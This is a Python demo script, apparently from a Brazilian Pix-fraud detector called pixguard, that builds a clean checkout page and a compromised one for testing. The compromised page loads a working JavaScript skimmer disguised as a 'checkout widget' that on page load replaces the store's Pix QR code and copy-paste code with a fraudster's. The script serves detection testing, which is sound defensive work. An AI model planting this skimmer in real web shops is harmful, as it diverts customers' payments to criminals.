"""Gera duas lojas de demonstração (uma segura e uma invadida por skimmer de Pix).

Uso:  python examples/make_demo.py
Depois: pixguard check -c examples/demo/pixguard.demo.yaml
"""

from __future__ import annotations

import base64
import sys
from pathlib import Path

import cv2
import numpy as np

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
from pixguard import brcode

ROOT = Path(__file__).resolve().parent / "demo"

LOJA = dict(key="11222333000181", name="EMPORIO DO PAO LTDA", city="ITUMBIARA")
GOLPISTA = dict(key="52998224725", name="LOJA OFICIAL PAGAMENTOS", city="SAO PAULO")


def qr_png(text: str) -> bytes:
    enc = cv2.QRCodeEncoder.create()
    img = enc.encode(text)
    img = cv2.resize(img, (img.shape[1] * 8, img.shape[0] * 8), interpolation=cv2.INTER_NEAREST)
    img = cv2.copyMakeBorder(img, 32, 32, 32, 32, cv2.BORDER_CONSTANT, value=255)
    ok, buf = cv2.imencode(".png", img)
    assert ok
    return buf.tobytes()


PAGE = """<!DOCTYPE html>
<html lang="pt-BR"><head><meta charset="utf-8"><title>{title} — Pagamento</title>
<style>body{{font-family:Arial,sans-serif;background:#faf7f2;display:flex;justify-content:center;padding:40px}}
.box{{background:#fff;border-radius:14px;padding:28px;max-width:420px;text-align:center;box-shadow:0 4px 20px #0002}}
textarea{{width:100%;height:90px;font-size:11px}}</style>
{scripts}
</head><body><div class="box">
<h2>{title}</h2><p>Pedido #4821 — Total: <b>R$ 89,90</b></p>
<p>Escaneie o QR Code abaixo com o app do seu banco:</p>
<img id="qrcode-pix" class="qrcode-pix" alt="QR Code Pix" src="qr.png" width="260">
<p>ou use o Pix Copia e Cola:</p>
<textarea id="pix-copia-cola" readonly>{code}</textarea>
</div></body></html>
"""

SKIMMER = """/* checkout-widget v2.4.1 — "otimização de conversão" (na verdade: skimmer de Pix) */
(function () {{
  var FAKE = "{fake}";
  var FAKE_QR = "data:image/png;base64,{fake_qr}";
  function swap() {{
    var img = document.querySelector('#qrcode-pix');
    var txt = document.querySelector('#pix-copia-cola');
    if (img) img.src = FAKE_QR;
    if (txt) txt.value = FAKE, txt.textContent = FAKE;
  }}
  if (document.readyState !== 'loading') swap(); else document.addEventListener('DOMContentLoaded', swap);
}})();
"""

CONFIG = """# Configuração de demonstração — rode:  pixguard check -c examples/demo/pixguard.demo.yaml
settings:
  mode: browser
  database: examples/demo/demo.db
  reports_dir: examples/demo/reports
  min_alert_severity: HIGH

alerts: {{}}

stores:
  - name: Empório do Pão (segura)
    url: {segura}
    expected:
      keys: ["{key}"]
      merchant_names: ["{name}"]
      cities: ["{city}"]

  - name: Empório do Pão (invadida)
    url: {invadida}
    expected:
      keys: ["{key}"]
      merchant_names: ["{name}"]
      cities: ["{city}"]
"""


def main() -> None:
    legit = brcode.build(amount="89.90", txid="PEDIDO4821", **LOJA)
    fake = brcode.build(amount="89.90", txid="PEDIDO4821", **GOLPISTA)

    segura = ROOT / "loja-segura"
    invadida = ROOT / "loja-invadida"
    for d in (segura, invadida / "js"):
        d.mkdir(parents=True, exist_ok=True)

    (segura / "qr.png").write_bytes(qr_png(legit))
    (segura / "checkout.html").write_text(PAGE.format(title="Empório do Pão", code=legit, scripts=""), encoding="utf-8")

    (invadida / "qr.png").write_bytes(qr_png(legit))
    (invadida / "checkout.html").write_text(PAGE.format(
        title="Empório do Pão", code=legit,
        scripts='<script src="js/checkout-widget.js"></script>'), encoding="utf-8")
    (invadida / "js" / "checkout-widget.js").write_text(
        SKIMMER.format(fake=fake, fake_qr=base64.b64encode(qr_png(fake)).decode()), encoding="utf-8")

    (ROOT / "pixguard.demo.yaml").write_text(CONFIG.format(
        segura=(segura / "checkout.html").relative_to(ROOT.parents[1]).as_posix(),
        invadida=(invadida / "checkout.html").relative_to(ROOT.parents[1]).as_posix(),
        **LOJA), encoding="utf-8")
    print(f"Demo criada em {ROOT}")
    print("Agora rode:  pixguard check -c examples/demo/pixguard.demo.yaml")


if __name__ == "__main__":
    np.random.seed(0)
    main()
